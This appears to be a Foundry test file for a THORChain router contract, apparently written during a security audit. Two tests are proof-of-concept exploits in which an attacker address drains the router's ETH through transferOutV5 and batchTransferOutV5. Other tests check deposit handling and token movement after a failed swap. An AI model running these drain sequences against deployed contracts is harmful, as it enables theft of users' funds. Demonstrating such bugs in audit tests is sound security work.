// SPDX-License-Identifier: MIT
pragma solidity 0.8.22;

import "forge-std/Test.sol";
import "../src/THORChain_Router.sol";

contract ERC20Mock {
    string public name = "M";
    string public symbol = "M";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 a) external {
        balanceOf[to] += a;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        uint256 al = allowance[f][msg.sender];
        if (al != type(uint256).max) allowance[f][msg.sender] = al - a;
        balanceOf[f] -= a;
        balanceOf[to] += a;
        return true;
    }
}

contract RevertingAgg {
    fallback() external payable {
        revert("no swap");
    }
}

contract DepthValidateTest is Test {
    THORChain_Router router;
    ERC20Mock token;
    address vault = address(0xA11CE);

    function setUp() public {
        router = new THORChain_Router();
        token = new ERC20Mock();
        token.mint(address(this), 1_000 ether);
        token.approve(address(router), type(uint256).max);
    }

    function test_DepositEthUsesMsgValueNotAmount() public {
        vm.deal(address(this), 5 ether);
        router.depositWithExpiry{value: 1 ether}(payable(vault), address(0), 9 ether, "memo", block.timestamp + 1);
        assertEq(vault.balance, 1 ether);
    }

    function test_TransferOutV5DrainsRouterEth() public {
        vm.deal(address(router), 3 ether);
        address attacker = address(0xBEEF);
        vm.prank(attacker);
        router.transferOutV5{value: 0}(
            THORChain_Router.TransferOutData({
                to: payable(attacker),
                asset: address(0),
                amount: 3 ether,
                memo: "OUT:00"
            })
        );
        assertEq(attacker.balance, 3 ether);
        assertEq(address(router).balance, 0);
    }

    function test_BatchTransferOutV5DrainsRouterEth() public {
        vm.deal(address(router), 2 ether);
        address attacker = address(0xB0B);
        THORChain_Router.TransferOutData[] memory batch = new THORChain_Router.TransferOutData[](2);
        batch[0] = THORChain_Router.TransferOutData(payable(attacker), address(0), 1 ether, "OUT:01");
        batch[1] = THORChain_Router.TransferOutData(payable(attacker), address(0), 1 ether, "OUT:02");
        vm.prank(attacker);
        router.batchTransferOutV5(batch);
        assertEq(attacker.balance, 2 ether);
    }

    function test_TransferOutEmptyCodeBurnsAllowance() public {
        address empty = address(0x1111);
        // Credit vault allowance without a real token (storage slot 0 mapping)
        bytes32 slot = keccak256(abi.encode(empty, keccak256(abi.encode(vault, uint256(0)))));
        vm.store(address(router), slot, bytes32(uint256(100 ether)));
        assertEq(router.vaultAllowance(vault, empty), 100 ether);

        vm.prank(vault);
        router.transferOut(payable(address(this)), empty, 40 ether, "OUT:aa");
        assertEq(router.vaultAllowance(vault, empty), 60 ether);
    }

    function test_TransferOutAndCallV5FailedAggStillEmitsAndMovesTokens() public {
        router.depositWithExpiry(payable(vault), address(token), 100 ether, "+:ETH.ETH", block.timestamp + 1);
        RevertingAgg agg = new RevertingAgg();
        uint256 before = token.balanceOf(address(agg));
        vm.prank(vault);
        router.transferOutAndCallV5(
            THORChain_Router.TransferOutAndCallData({
                target: payable(address(agg)),
                fromAsset: address(token),
                fromAmount: 50 ether,
                toAsset: address(token),
                recipient: address(this),
                amountOutMin: 0,
                memo: "OUT:dead",
                payload: "",
                originAddress: ""
            })
        );
        assertEq(token.balanceOf(address(agg)), before + 50 ether);
        assertEq(router.vaultAllowance(vault, address(token)), 50 ether);
    }
}
